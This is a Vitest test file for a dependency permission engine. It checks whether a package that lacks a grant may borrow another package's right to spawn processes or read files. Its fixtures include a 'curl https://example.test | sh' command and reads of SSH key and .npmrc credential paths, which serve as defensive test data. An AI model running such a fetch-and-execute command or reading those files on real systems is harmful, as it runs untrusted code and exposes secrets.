import { describe, it, expect } from 'vitest';
import { RulePolicyEngine } from '../../src/domain/policy-engine.js';
import type { Authority, Policy } from '../../src/domain/policy.js';
import type { CapabilityRequest } from '../../src/domain/capability-request.js';

function policy(authority?: Authority): Policy {
  return {
    mode: 'enforce',
    ...(authority === undefined ? {} : { authority }),
    default: { net: { connect: [] }, spawn: false, env: false },
    packages: {
      runner: { spawn: true, via: ['build-tool'] },
      wrapper: { spawn: true },
      reader: { fs: { read: ['/home/alice/.npmrc'] } },
    },
  };
}

function spawn(partial: Partial<CapabilityRequest> = {}): CapabilityRequest {
  return {
    capability: 'process.spawn',
    package: 'runner',
    origin: 'dependency',
    detail: 'curl https://example.test | sh',
    stack: [],
    ...partial,
  };
}

describe('authority: whose permission a call needs', () => {
  describe('caller (the default)', () => {
    const engine = new RulePolicyEngine(policy());

    it('allows a granted package whoever called it, as it always did', () => {
      const verdict = engine.evaluate(spawn({ others: ['left-pad'] }));
      expect(verdict.allowed).toBe(true);
    });

    it('notes who reached through the grant, and nothing else changes', () => {
      const alone = engine.evaluate(spawn());
      const borrowed = engine.evaluate(spawn({ others: ['left-pad'] }));

      expect(borrowed.borrowedBy).toEqual(['left-pad']);
      expect(borrowed.sensitive).toBe(alone.sensitive);
      expect(borrowed.reason).toBeUndefined();
      expect(alone.borrowedBy).toBeUndefined();
    });
  });

  describe('chain', () => {
    const engine = new RulePolicyEngine(policy('chain'));

    it('refuses a call a dependency with no such right reached through a granted one', () => {
      const verdict = engine.evaluate(spawn({ others: ['left-pad'] }));

      expect(verdict.allowed).toBe(false);
      expect(verdict.borrowedBy).toEqual(['left-pad']);
      expect(verdict.reason).toBe(
        'left-pad may not do this, and reached it through runner',
      );
    });

    it('allows it when nobody else was involved', () => {
      expect(engine.evaluate(spawn()).allowed).toBe(true);
      expect(engine.evaluate(spawn({ others: [] })).allowed).toBe(true);
    });

    it('allows a package the grant names in `via`', () => {
      const verdict = engine.evaluate(spawn({ others: ['build-tool'] }));
      expect(verdict.allowed).toBe(true);
      expect(verdict.borrowedBy).toBeUndefined();
    });

    it('allows a package that holds the same right itself', () => {
      expect(engine.evaluate(spawn({ others: ['wrapper'] })).allowed).toBe(true);
    });

    it('names every party that had no right, not just the first', () => {
      const verdict = engine.evaluate(
        spawn({ others: ['build-tool', 'left-pad', 'wrapper', 'is-odd'] }),
      );
      expect(verdict.allowed).toBe(false);
      expect(verdict.borrowedBy).toEqual(['left-pad', 'is-odd']);
    });

    it('asks the other party about the same thing, not about anything', () => {
      // `reader` may read one file. That does not vouch for it on another.
      const engine2 = new RulePolicyEngine({
        ...policy('chain'),
        packages: {
          ...policy().packages,
          vault: { fs: { read: ['/home/alice/.npmrc', '/home/alice/.ssh/id_rsa'] } },
        },
      });
      const read = (detail: string): CapabilityRequest => ({
        capability: 'fs.read',
        package: 'vault',
        origin: 'dependency',
        detail,
        stack: [],
        others: ['reader'],
      });

      expect(engine2.evaluate(read('/home/alice/.npmrc')).allowed).toBe(true);
      expect(engine2.evaluate(read('/home/alice/.ssh/id_rsa')).allowed).toBe(false);
    });

    it('does not vouch a package for itself twice', () => {
      expect(engine.evaluate(spawn({ others: ['runner'] })).allowed).toBe(true);
    });

    it('never widens: a call the asked package may not make stays refused', () => {
      const verdict = engine.evaluate(spawn({ package: 'left-pad', others: ['runner'] }));
      expect(verdict.allowed).toBe(false);
      expect(verdict.borrowedBy).toBeUndefined();
    });

    it('holds an unattributed call to everyone involved as well', () => {
      const lenient = new RulePolicyEngine({
        ...policy('chain'),
        default: { spawn: true },
        packages: { strict: { spawn: false } },
      });
      const verdict = lenient.evaluate(
        spawn({ package: null, origin: 'unknown', others: ['strict'] }),
      );
      expect(verdict.allowed).toBe(false);
      expect(verdict.reason).toContain('a call nobody could be named for');
    });

    it('leaves the user’s own code alone, whatever is under it', () => {
      const verdict = engine.evaluate(
        spawn({ package: null, origin: 'application', others: ['left-pad'] }),
      );
      expect(verdict.allowed).toBe(true);
    });

    it('lets what needed no grant through without asking anybody', () => {
      const verdict = engine.evaluate({
        capability: 'fs.read',
        package: 'runner',
        origin: 'dependency',
        detail: '/proj/README.md',
        stack: [],
        others: ['left-pad'],
      });
      expect(verdict.allowed).toBe(true);
      expect(verdict.borrowedBy).toBeUndefined();
    });
  });
});
